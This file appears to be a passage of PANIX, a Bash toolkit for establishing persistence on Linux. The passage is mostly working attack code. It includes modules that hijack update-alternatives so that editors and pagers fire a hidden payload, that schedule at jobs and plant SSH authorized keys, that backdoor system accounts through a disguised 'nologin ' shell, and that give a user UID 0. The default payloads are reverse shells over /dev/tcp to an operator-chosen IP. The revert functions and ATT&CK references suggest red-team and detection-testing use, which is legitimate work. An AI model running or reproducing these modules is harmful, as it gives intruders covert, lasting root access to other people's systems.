#!/bin/bash
RED='\033[0;31m'
NC='\033[0m'

print_banner() {
	echo ""
	echo " __                      "
	echo "|__)  /\  |\\ | | \\_/   "
	echo "|    /~~\\ | \\| | / \\  "
	echo "                         "
	echo "@RFGroenewoud"
	echo ""
}

check_root() {
	if [[ $EUID -ne 0 ]]; then
		return 1
	else
		return 0
	fi
}

usage_user() {
	echo -e "${RED}[!] Warning: More features are available when running as root.${NC}"
	echo ""
	echo "Low Privileged User Options:"
	echo ""
	echo "  --at                   At job persistence"
	echo "  --authorized-keys      Add public key to authorized keys"
	echo "  --bind-shell           Execute backgrounded bind shell (supports multiple LOLBins)"
	echo "  --cron                 Cron job persistence"
	echo "  --dbus                 D-Bus session bus persistence (auto-executes on user login)"
	echo "  --git                  Git persistence"
	echo "  --less                 Less pager persistence (lessfilter)"
	echo "  --malicious-container  Docker container with host escape (requires docker group permissions)"
	echo "  --python-pth           Python .pth file persistence (pth/sitecustomize/usercustomize)"
	echo "  --reverse-shell        Reverse shell persistence (supports multiple LOLBins)"
	echo "  --shell-profile        Shell profile persistence"
	echo "  --ssh-key              SSH key persistence"
	echo "  --systemd              Systemd service persistence"
	echo "  --systemd-dropin       Systemd .conf drop-in override persistence"
	echo "  --web-shell            Web shell persistence (PHP/Python)"
	echo "  --xdg                  XDG autostart persistence"
	echo "  --graphical-session    Graphical session persistence (GDM/LightDM/SDDM/Xsession.d/Wayland)"
	echo "  --revert               Revert most changes made by PANIX' default options"
	echo "  --mitre-matrix         Display the MITRE ATT&CK Matrix for PANIX"
	echo "  --quiet (-q)           Quiet mode (no banner)"
}

usage_root() {
	echo ""
	echo "Root User Options:"
	echo ""
	echo "  --at                   At job persistence"
	echo "  --authorized-keys      Add public key to authorized keys"
	echo "  --alternatives         Alternatives (update-alternatives) persistence"
	echo "  --backdoor-user        Create backdoor user"
	echo "  --backdoor-system-user Create backdoor system user"
	echo "  --bind-shell           Execute backgrounded bind shell (supports multiple LOLBins)"
	echo "  --cap                  Add capabilities persistence"
	echo "  --create-user          Create a new user"
	echo "  --cron                 Cron job persistence"
	echo "  --dbus                 D-Bus persistence (system bus / session bus hijacking)"
	echo "  --generator            Generator persistence"
	echo "  --git                  Git hook/pager persistence"
	echo "  --grub                 GRUB bootloader persistence"
	echo "  --hwcaps               glibc-hwcaps shared library hijacking (no LD_PRELOAD, no config)"
	echo "  --initd                SysV Init (init.d) persistence"
	echo "  --initramfs            Initramfs persistence"
	echo "  --ld-preload           LD_PRELOAD backdoor persistence"
	echo "  --less                 Less pager persistence (lessfilter/lesspipe)"
	echo "  --lkm                  Loadable Kernel Module (LKM) persistence"
	echo "  --logrotate            Logrotate postrotate persistence"
	echo "  --malicious-container  Docker container with host escape"
	echo "  --malicious-package    Build and Install a package for persistence (DPKG/RPM)"
	echo "  --motd                 Message Of The Day (MOTD) persistence (not available on RHEL derivatives)"
	echo "  --network-manager      NetworkManager dispatcher script persistence"
	echo "  --nss                  NSS module persistence (dlopen'd into sudo, su, sshd, id, etc.)"
	echo "  --package-manager      Package Manager persistence (APT/YUM/DNF)"
	echo "  --pam                  Pluggable Authentication Module (PAM) persistence (backdoored PAM & pam_exec)"
	echo "  --passwd-user          Add user to /etc/passwd directly"
	echo "  --password-change      Change user password"
	echo "  --polkit               Allow pkexec as any user through Polkit"
	echo "  --python-pth           Python .pth file persistence (pth/sitecustomize/usercustomize)"
	echo "  --rc-local             Run Control (rc.local) persistence"
	echo "  --reverse-shell        Reverse shell persistence (supports multiple LOLBins)"
	echo "  --rootkit              Diamorphine (LKM) rootkit persistence"
	echo "  --shadow-suid          Shadow SUID persistence (binfmt_misc, invisible to find -perm)"
	echo "  --shell-profile        Shell profile persistence"
	echo "  --ssh-key              SSH key persistence"
	echo "  --sshd-opts            SSHD AuthorizedKeysCommand proxy persistence"
	echo "  --sudoers              Sudoers persistence"
	echo "  --suid                 SUID persistence"
	echo "  --system-binary        System binary persistence"
	echo "  --systemd              Systemd service persistence"
	echo "  --systemd-dropin       Systemd .conf drop-in override persistence"
	echo "  --tmpfiles             Tmpfiles.d persistence enabler (self-healing profile.d payload)"
	echo "  --udev                 Udev (driver) persistence"
	echo "  --web-shell            Web shell persistence (PHP/Python)"
	echo "  --xdg                  XDG autostart persistence"
	echo "  --graphical-session    Graphical session persistence (GDM/LightDM/SDDM/Xsession.d/Wayland)"
	echo "  --revert               Revert most changes made by PANIX' default options"
	echo "  --mitre-matrix         Display the MITRE ATT&CK Matrix for PANIX"
	echo "  --quiet (-q)           Quiet mode (no banner)"
	echo ""
}

# All revert functions
revert_all() {
	echo "[+] Reverting all modules..."
	
	local modules=(
		revert_alternatives
		revert_at
		revert_authorized_keys
		revert_backdoor_user
		revert_bind_shell
		revert_cap
		revert_create_user
		revert_cron
		revert_dbus
		revert_generator
		revert_git
		revert_grub
		revert_hwcaps
		revert_initd
		revert_initramfs
		revert_ld_preload
		revert_less
		revert_lkm
		revert_logrotate
		revert_malicious_container
		revert_malicious_package
		revert_motd_backdoor
		revert_network_manager
		revert_nss
		revert_package_manager
		revert_pam
		revert_passwd_user
		revert_password_change
		revert_polkit
		revert_python_pth
		revert_rc_local
		revert_reverse_shell
		revert_rootkit
		revert_shadow_suid
		revert_shell_profile
		revert_ssh_key
		revert_sshd_opts
		revert_sudoers
		revert_suid
		revert_system_binary
		revert_systemd
		revert_systemd_dropin
		revert_tmpfiles
		revert_udev
		revert_web_shell
		revert_xdg
		revert_graphical_session
	)

	# Disable exit on error
	set +e

	for module in "${modules[@]}"; do
		echo ""
		echo "######################### [+] Reverting $module... #########################"
		echo ""

		# Check if the module exists
		if ! command -v "$module" &>/dev/null; then
			echo "[-] Function $module not found. Skipping..."
			continue
		fi

		# Execute the module and capture its exit status
		"$module"
		local exit_code=$?
		if [[ $exit_code -eq 0 ]]; then
			echo ""
			echo "[+] $module reverted successfully."
			echo ""
		else
			echo ""
			echo "[-] Failed to revert $module. Exit Code: $exit_code"
			echo ""
		fi
	done

	# Re-enable exit on error
	set -e

	echo "[+] Reversion of all modules complete."
}


# Module: setup_alternatives.sh
setup_alternatives() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_group=""

	# Alternatives (update-alternatives) persistence.
	#
	# Abuses the Debian/Ubuntu alternatives system to register a malicious
	# wrapper script with a high priority for common alternative groups
	# (editor, pager, vi, view, etc.). When any program invokes the
	# alternative (e.g. visudo → editor, man → pager), the wrapper
	# fires the payload and then exec's the original binary transparently.
	#
	# Root only: update-alternatives requires root.
	#
	# Triggers include:
	#   - editor:  visudo, crontab -e, git commit, systemctl edit
	#   - pager:   sensible-pager, pager <file>
	#
	# To test: sudo visudo (for editor), or man ls (for pager)
	#
	# Ref: man update-alternatives

	usage_alternatives() {
		echo "Usage: ./panix.sh --alternatives [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --target <group>                   Target alternative group (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --target <group>                   Target alternative group (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--target )
				shift
				target_group="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --alternatives --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific group):"
				echo "sudo ./panix.sh --alternatives --default --ip 10.10.10.10 --port 1337 --target editor"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --alternatives --custom --payload '/tmp/backdoor.sh' --target pager"
				exit 0
				;;
			--help|-h )
				usage_alternatives
				exit 0
				;;
			* )
				echo "Invalid option for --alternatives: $1"
				echo "Try './panix.sh --alternatives --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "update-alternatives requires root."
		exit 1
	fi

	# Check update-alternatives is available
	if ! command -v update-alternatives &>/dev/null; then
		echo "Error: update-alternatives is not installed or not in PATH."
		echo "This technique requires a Debian/Ubuntu-based system (or one with the alternatives system)."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --alternatives --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine which alternative groups to target
	# ================================================================
	# Each group needs:
	#   - The group name (e.g. "editor")
	#   - The symlink path (e.g. /usr/bin/editor)
	#   - The original binary that the alternative currently points to

	local groups_to_target=()

	if [[ -n "$target_group" ]]; then
		groups_to_target=("$target_group")
	else
		# Auto-detect: target all registered groups that exist
		local candidates=("editor" "pager")
		for candidate in "${candidates[@]}"; do
			if update-alternatives --display "$candidate" &>/dev/null; then
				groups_to_target+=("$candidate")
			fi
		done

		if [[ ${#groups_to_target[@]} -eq 0 ]]; then
			echo "[-] Error: No suitable alternative groups found."
			echo "    Specify one with --target <group>."
			exit 1
		fi
	fi

	# ================================================================
	# Deploy wrapper scripts for each target group
	# ================================================================

	local deployed=0
	local wrapper_dir="/usr/local/lib/.panix"
	mkdir -p "$wrapper_dir"

	for group in "${groups_to_target[@]}"; do
		echo ""
		echo "[*] Processing alternative group: $group"

		# Get the symlink path for this group.
		# "update-alternatives --display editor" outputs a line like:
		#   link editor is /usr/bin/editor
		local link_path
		link_path=$(update-alternatives --display "$group" 2>/dev/null | grep "^  link $group is " | awk '{print $NF}')

		if [[ -z "$link_path" ]]; then
			# Fallback: common symlink paths
			case "$group" in
				editor) link_path="/usr/bin/editor" ;;
				pager)  link_path="/usr/bin/pager" ;;
				*)      link_path="/usr/bin/$group" ;;
			esac
			echo "[*] Using fallback link path: $link_path"
		fi

		# Resolve the current "best" alternative (the actual binary)
		local original_binary
		original_binary=$(update-alternatives --display "$group" 2>/dev/null | grep "link currently points to" | awk '{print $NF}')

		if [[ -z "$original_binary" ]]; then
			# Fallback: resolve the symlink
			original_binary=$(readlink -f "$link_path" 2>/dev/null)
		fi

		if [[ -z "$original_binary" || ! -f "$original_binary" ]]; then
			echo "[-] Warning: Could not determine the current binary for '$group'. Skipping."
			continue
		fi

		echo "[*] Current $group binary: $original_binary"

		local wrapper_script="${wrapper_dir}/.panix-${group}"

		# Create the wrapper script:
		# 1. Fire the payload (backgrounded, detached)
		# 2. exec the original binary with all args (transparent to the caller)
		cat > "$wrapper_script" <<-WRAPPER
		#!/bin/sh
		# PANIX
		${payload}
		exec ${original_binary} "\$@"
		WRAPPER
		chmod +x "$wrapper_script"
		echo "[+] Created wrapper script: $wrapper_script"

		# Register with update-alternatives at priority 999 (highest)
		echo "[*] Running: update-alternatives --install $link_path $group $wrapper_script 999"
		local install_output
		install_output=$(update-alternatives --install "$link_path" "$group" "$wrapper_script" 999 2>&1)
		if [[ $? -ne 0 ]]; then
			echo "[-] Error: Failed to register alternative for '$group'."
			echo "    $install_output"
			rm -f "$wrapper_script"
			continue
		fi

		# Force-set our wrapper as the active alternative
		update-alternatives --set "$group" "$wrapper_script" 2>/dev/null
		echo "[+] Registered and activated alternative: $group -> $wrapper_script (priority 999)"

		deployed=$((deployed + 1))
	done

	if [[ $deployed -eq 0 ]]; then
		echo ""
		echo "[-] Error: No alternatives were deployed."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Alternatives persistence established!"
	echo "[*] Deployed $deployed alternative group(s): ${groups_to_target[*]}"
	echo "[*] Wrapper scripts stored in: $wrapper_dir"
	echo "[*] Payload fires when any program invokes the hijacked alternative."
	echo "[*] Triggers:"
	for group in "${groups_to_target[@]}"; do
		case "$group" in
			editor) echo "    - editor: visudo, crontab -e, git commit, systemctl edit, select-editor" ;;
			pager)  echo "    - pager:  sensible-pager, pager <file>" ;;
			*)      echo "    - $group: any program that calls /usr/bin/$group" ;;
		esac
	done
	echo "[*] To verify: update-alternatives --display <group>"
}

# Revert Module: revert_alternatives.sh
revert_alternatives() {
	usage_revert_alternatives() {
		echo "Usage: ./panix.sh --revert alternatives"
		echo "Reverts any changes made by the setup_alternatives module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local wrapper_dir="/usr/local/lib/.panix"

	# ================================================================
	# Remove PANIX alternatives from the alternatives system
	# ================================================================
	# Scan all registered alternative groups for PANIX wrapper scripts.

	if command -v update-alternatives &>/dev/null; then
		# Get all alternative group names
		local groups
		groups=$(update-alternatives --get-selections 2>/dev/null | awk '{print $1}')

		for group in $groups; do
			# Check if the current selection points to a PANIX wrapper
			local current
			current=$(update-alternatives --display "$group" 2>/dev/null | grep "link currently points to" | awk '{print $NF}')

			if [[ -n "$current" ]] && echo "$current" | grep -q "panix" 2>/dev/null; then
				# Remove the PANIX alternative entry
				update-alternatives --remove "$group" "$current" 2>/dev/null
				if [[ $? -eq 0 ]]; then
					echo "[+] Removed PANIX alternative for group '$group': $current"
					found=1
				else
					echo "[-] Warning: Failed to remove alternative for '$group'."
				fi
			fi

			# Also scan all registered alternatives for this group (not just current)
			update-alternatives --display "$group" 2>/dev/null | grep "^/" | while read -r alt_line; do
				local alt_path
				alt_path=$(echo "$alt_line" | awk '{print $1}')
				if [[ -n "$alt_path" ]] && echo "$alt_path" | grep -q "panix" 2>/dev/null; then
					update-alternatives --remove "$group" "$alt_path" 2>/dev/null
					if [[ $? -eq 0 ]]; then
						echo "[+] Removed PANIX alternative for group '$group': $alt_path"
						found=1
					fi
				fi
			done
		done
	fi

	# ================================================================
	# Remove PANIX wrapper scripts
	# ================================================================

	if [[ -d "$wrapper_dir" ]]; then
		for wrapper in "${wrapper_dir}"/.panix-*; do
			if [[ -f "$wrapper" ]] && grep -q "# PANIX" "$wrapper" 2>/dev/null; then
				rm -f "$wrapper"
				echo "[+] Removed wrapper script: $wrapper"
				found=1
			fi
		done

		# Clean up the directory if empty
		if [[ -z "$(ls -A "$wrapper_dir" 2>/dev/null)" ]]; then
			rmdir "$wrapper_dir" 2>/dev/null
			echo "[+] Removed empty directory: $wrapper_dir"
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX alternatives persistence artifacts found."
	else
		echo "[+] Alternatives persistence reverted."
		echo "[*] The system will auto-select the next highest-priority alternative."
		echo "[*] Verify with: update-alternatives --display editor"
	fi

	return 0
}

# Module: setup_at.sh
setup_at() {
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""
	local time=""

	usage_at() {
		echo "Usage: ./panix.sh --at [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default at settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "  --time <time>                Specify time for at job (e.g., now + 1 minute)"
		echo "--custom                     Use custom at settings"
		echo "  --command <command>          Specify custom persistence command"
		echo "  --time <time>                Specify time for at job (e.g., now + 1 minute)"
        echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--command )
				shift
				command=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--time )
				shift
				time=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --at --default --ip 10.10.10.10 --port 1337 --time \"now + 1 minute\""
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --at --custom --command \"/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --time \"now + 1 minute\""
				exit 0
				;;
			--help|-h)
				usage_at
				exit 0
				;;
			* )
				echo "Invalid option for --at: $1"
				echo "Try './panix.sh --at --help' for more information."
				exit 1
		esac
		shift
	done

	if ! command -v at &> /dev/null; then
		echo "Error: 'at' binary is not present. Please install 'at' to use this mechanism."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --at --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port || -z $time ]]; then
			echo "Error: --ip, --port, and --time must be specified when using --default."
			echo "Try './panix.sh --at --help' for more information."
			exit 1
		fi
		echo "/bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'" | at $time
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $time ]]; then
			echo "Error: --command and --time must be specified when using --custom."
			echo "Try './panix.sh --at --help' for more information."
			exit 1
		fi
		echo "$command" | at $time
	else
		echo "Error: Either --default or --custom must be specified for --at."
		echo "Try './panix.sh --at --help' for more information."
		exit 1
	fi

	echo "[+] At job persistence established!"
}

# Revert Module: revert_at.sh
revert_at() {
	usage_revert_at() {
		echo "Usage: ./panix.sh --revert at"
		echo "Reverts any changes made by the setup_at module."
	}

	if ! command -v at &> /dev/null; then
		echo "Error: 'at' binary is not present. Cannot revert 'at' jobs."
		return 1
	fi

	# Fetch all queued `at` jobs
	jobs=$(atq | awk '{print $1}')
	if [[ -z "$jobs" ]]; then
		echo "[-] No 'at' jobs found to revert."
		return 0
	fi

	# Iterate over each job, check its command, and remove if it matches known patterns
	for job in $jobs; do
		job_info=$(at -c "$job")
		if [[ "$job_info" =~ "sh -i >& /dev/tcp" || "$job_info" =~ "/bin/bash -c" ]]; then
			atrm "$job"
			echo "[+] Removed matching 'at' job with ID $job."
		fi
	done

    return 0
}

# Module: setup_authorized_keys.sh
setup_authorized_keys() {
	local key=""
	local path=""
	local default=0
	local custom=0

	usage_authorized_keys() {
		if check_root; then
			echo "Usage: ./panix.sh --authorized-keys [OPTIONS]"
			echo "Root User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default authorized keys settings"
			echo "  --key <key>                  Specify the public key"
			echo "--custom                     Use custom authorized keys settings"
			echo "  --key <key>                  Specify the public key"
			echo "  --path <path>                Specify custom authorized keys file path"
            echo "--help|-h                    Show this help message"
		else
			echo "Usage: ./panix.sh --authorized-keys [OPTIONS]"
			echo "Low Privileged User Options:"
			echo "--examples                   Display command examples"
			echo "--default                    Use default authorized keys settings"
			echo "  --key <key>                  Specify the public key"
            echo "--help|-h                    Show this help message"
		fi
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--key )
				shift
				key=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --authorized-keys --default --key <public_key>"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --authorized-keys --custom --key <public_key> --path /home/user/.ssh/authorized_keys"
				exit 0
				;;
			--help|-h)
				usage_authorized_keys
				exit 0
				;;
			* )
				echo "Invalid option for --authorized-keys: $1"
				echo "Try './panix.sh --authorized-keys --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --authorized-keys --help' for more information."
		exit 1
	elif [[ -z $key ]]; then
		echo "Error: --key must be specified."
		echo "Try './panix.sh --authorized-keys --help' for more information."
		exit 1
	fi

	if check_root; then
		if [[ $default -eq 1 ]]; then
			path="/root/.ssh/authorized_keys"
		elif [[ $custom -eq 1 && -n $path ]]; then
			mkdir -p $(dirname $path)
		else
			echo "Error: --path must be specified with --custom for root."
			echo "Try './panix.sh --authorized-keys --help' for more information."
			exit 1
		fi
	else
		if [[ $default -eq 1 ]]; then
			local current_user=$(whoami)
			path="/home/$current_user/.ssh/authorized_keys"
		else
			echo "Error: Only root can use --custom for --authorized-keys."
			echo "Try './panix.sh --authorized-keys --help' for more information."
			exit 1
		fi
	fi

	mkdir -p $(dirname $path)
	echo "[+] Backing up authorized_keys file to $path.bak"
	cp $path $path.bak
	echo $key >> $path
	chmod 600 $path

	echo "[+] Authorized_keys persistence established!"
}

# Revert Module: revert_authorized_keys.sh
revert_authorized_keys() {
	local path=""

	usage_revert_authorized_keys() {
		echo "Usage: ./panix.sh --revert authorized-keys"
		echo "Reverts any changes made by the setup_authorized_keys module."
	}

	if check_root; then
		path="/root/.ssh/authorized_keys"
	else
		local current_user=$(whoami)
		path="/home/$current_user/.ssh/authorized_keys"
	fi

	if [[ -f "${path}.bak" ]]; then
		echo "[+] Restoring backup from ${path}.bak to $path."
		mv "${path}.bak" "$path"
		chmod 600 "$path"
		echo "[+] Revert complete: Restored $path from backup."
		return 1
	else
		echo "[-] Backup file ${path}.bak not found. No changes made."
		return 0
	fi

	return 0
}

# Module: setup_backdoor_system_user.sh
setup_backdoor_system_user() {
	local key=""
	local user=""
	local path=""
	local default=0
	local custom=0

	usage_backdoor_system_user() {
		echo "Usage: ./panix.sh --backdoor-system-user [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default authorized keys settings"
		echo "  --key <key>                  Specify the public key"
		echo "--custom                     Use custom settings for a specified user"
		echo "  --user <user>                Specify the user"
		echo "  --key <key>                  Specify the public key"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--key )
				shift
				key=$1
				;;
			--user )
				shift
				user=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --backdoor-system-user --default --key <public_key>"
				echo "--custom:"
				echo "./panix.sh --backdoor-system-user --custom --user <username> --key <public_key>"
				exit 0
				;;
			--help|-h)
				usage_backdoor_system_user
				exit 0
				;;
			* )
				echo "Invalid option for --backdoor-system-user: $1"
				echo "Try './panix.sh --backdoor-system-user --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --backdoor-system-user --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $key ]]; then
			echo "Error: --key must be specified with --default."
			echo "Try './panix.sh --backdoor-system-user --help' for more information."
			exit 1
		fi

		# Locate the 'news' user
		local user_entry=$(grep "^news:" /etc/passwd)
		if [[ -z "$user_entry" ]]; then
			# Fallback to 'nobody' user
			user_entry=$(grep "^nobody:" /etc/passwd)
			if [[ -z "$user_entry" ]]; then
				echo "Error: Neither 'news' nor 'nobody' user exists on this system."
				exit 1
			fi
		fi
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $user || -z $key ]]; then
			echo "Error: Both --user and --key must be specified with --custom."
			echo "Try './panix.sh --backdoor-system-user --help' for more information."
			exit 1
		fi

		# Locate the specified user
		user_entry=$(grep "^$user:" /etc/passwd)
		if [[ -z "$user_entry" ]]; then
			echo "Error: Specified user '$user' does not exist in /etc/passwd."
			exit 1
		fi

		# Check if the user's shell is /bin/false
		local user_shell=$(echo "$user_entry" | cut -d: -f7)
		if [[ "$user_shell" == "/bin/false" ]]; then
			echo "Error: Specified user '$user' has '/bin/false' as their shell. Please choose another user."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --backdoor-system-user --help' for more information."
		exit 1
	fi

	# Extract the home directory for the user
	local home_dir=$(echo "$user_entry" | cut -d: -f6)
	if [[ -z "$home_dir" ]]; then
		echo "Error: Unable to determine the home directory for the user."
		exit 1
	fi

	# Create the .ssh directory
	mkdir -p "$home_dir/.ssh"
	chmod 755 "$home_dir/.ssh"  # Set directory permissions to be accessible by others

	# Write the public key to authorized_keys
	echo "$key" > "$home_dir/.ssh/authorized_keys"
	chmod 644 "$home_dir/.ssh/authorized_keys"  # Set file permissions to be readable by others

	echo "[+] Authorized_keys persistence established for user: $(echo "$user_entry" | cut -d: -f1)"

	# Check and add "nologin " to /etc/shells if not already present
	if ! grep -q "nologin " /etc/shells; then
		echo "nologin " >> /etc/shells
		echo "[+] Added 'nologin ' to /etc/shells"
	else
		echo "[+] 'nologin ' already exists in /etc/shells. Skipping."
	fi

	# Copy /bin/dash to '/usr/sbin/nologin '
	cp /bin/dash "/usr/sbin/nologin "
	echo "[+] Copied /bin/dash to '/usr/sbin/nologin '"

	# Modify /etc/passwd to include the trailing space in the shell path
	local username=$(echo "$user_entry" | cut -d: -f1)
	sed -i "/^$username:/s|:/usr/sbin/nologin$|:/usr/sbin/nologin |" /etc/passwd
	echo "[+] Modified /etc/passwd to update shell path for user: $username"

	echo "[+] System user backdoor persistence established for user: $(echo "$user_entry" | cut -d: -f1)"
}

# Revert Module: revert_backdoor_system_user.sh
revert_backdoor_system_user() {
	usage_revert_backdoor_system_user() {
		echo "Usage: ./panix.sh --revert backdoor-system-user"
		echo "Reverts any changes made by the setup_backdoor_system_user module for the default option."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Define users to check
	# Add custom users here if you want to revert them
	local users=("news" "nobody")

	for user in "${users[@]}"; do
		# Check if user exists in /etc/passwd
		user_entry=$(grep "^$user:" /etc/passwd)
		if [[ -n "$user_entry" ]]; then
			# Extract home directory
			home_dir=$(echo "$user_entry" | cut -d: -f6)

			if [[ -d "$home_dir/.ssh" ]]; then
				# Remove the .ssh directory
				echo "[+] Removing .ssh directory for user: $user"
				rm -rf "$home_dir/.ssh"
				if [[ $? -eq 0 ]]; then
					echo "[+] Successfully removed .ssh directory for $user."
				else
					echo "[-] Failed to remove .ssh directory for $user."
				fi
			else
				echo "[+] No .ssh directory found for $user."
			fi

			# Restore /etc/passwd entry for the user
			echo "[+] Checking /etc/passwd entry for user: $user"
			if grep -q ":$home_dir:/usr/sbin/nologin " /etc/passwd; then
				echo "[+] Reverting /etc/passwd entry for user: $user"
				sed -i "s|:$home_dir:/usr/sbin/nologin |:$home_dir:/usr/sbin/nologin|" /etc/passwd
				if [[ $? -eq 0 ]]; then
					echo "[+] Successfully reverted /etc/passwd entry for $user."
				else
					echo "[-] Failed to revert /etc/passwd entry for $user."
				fi
			else
				echo "[+] No modifications found for /etc/passwd entry of user: $user. Skipping."
			fi
		fi
	done

	# Remove '/usr/sbin/nologin ' if it exists
	if [[ -f "/usr/sbin/nologin " ]]; then
		echo "[+] Removing '/usr/sbin/nologin '"
		rm -f "/usr/sbin/nologin "
		if [[ $? -eq 0 ]]; then
			echo "[+] Successfully removed '/usr/sbin/nologin '."
		else
			echo "[-] Failed to remove '/usr/sbin/nologin '."
		fi
	else
		echo "[+] '/usr/sbin/nologin ' not found. Skipping."
	fi

	# Revert changes to /etc/shells
	if grep -q "nologin " /etc/shells; then
		echo "[+] Reverting /etc/shells to remove 'nologin ' entry."
		sed -i '/nologin /d' /etc/shells
		if [[ $? -eq 0 ]]; then
			echo "[+] Successfully removed 'nologin ' from /etc/shells."
		else
			echo "[-] Failed to revert changes in /etc/shells."
		fi
	else
		echo "[+] 'nologin ' not found in /etc/shells. Skipping."
	fi

	return 0
}

# Module: setup_backdoor_user.sh
setup_backdoor_user() {
	local username=""

	usage_backdoor_user() {
		echo "Usage: ./panix.sh --backdoor-user [OPTIONS]"
		echo "--examples                 Display command examples"
		echo "--username <username>      Specify the username"
        echo "--help|-h                  Show this help message"
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	while [[ "$1" != "" ]]; do
		case $1 in
			--username )
				shift
				username=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --backdoor-user --username <username>"
				exit 0
				;;
			--help|-h)
				usage_backdoor_user
				exit 0
				;;
			* )
				echo "Invalid option for --backdoor-user: $1"
				echo "Try './panix.sh --backdoor-user --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $username ]]; then
		echo "Error: --username must be specified."
		echo "Try './panix.sh --backdoor-user --help' for more information."
		exit 1
	fi

	usermod -u 0 -o $username

	if [[ $? -eq 0 ]]; then
		echo "[+] User $username has been modified to have UID 0 (root privileges)."
	else
		echo "[-] Failed to modify user $username."
		exit 1
	fi
	echo "[+] Backdoor user persistence established!"
}

# Revert Module: revert_backdoor_user.sh
revert_backdoor_user() {
	usage_revert_backdoor_user() {
		echo "Usage: ./panix.sh --revert backdoor-user"
		echo "Reverts any changes made by the setup_backdoor_user module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Find users with UID 0 and not named 'root'
	backdoor_users=$(awk -F: '($3 == 0) && ($1 != "root") {print $1}' /etc/passwd)

	if [[ -z "$backdoor_users" ]]; then
		echo "[+] No backdoor users found."
		return 0
	fi

	for username in $backdoor_users; do
		echo "[+] Found backdoor user: $username"

		# Get next available UID above 1000
		next_uid=$(awk -F: 'BEGIN {max=999} ($3>=1000 && $3>max) {max=$3} END {print max+1}' /etc/passwd)

		# Backup /etc/passwd before making changes
		cp /etc/passwd /etc/passwd.bak
		echo "[+] Backup of /etc/passwd created at /etc/passwd.bak"

		# Use sed to change the UID from 0 to next available UID
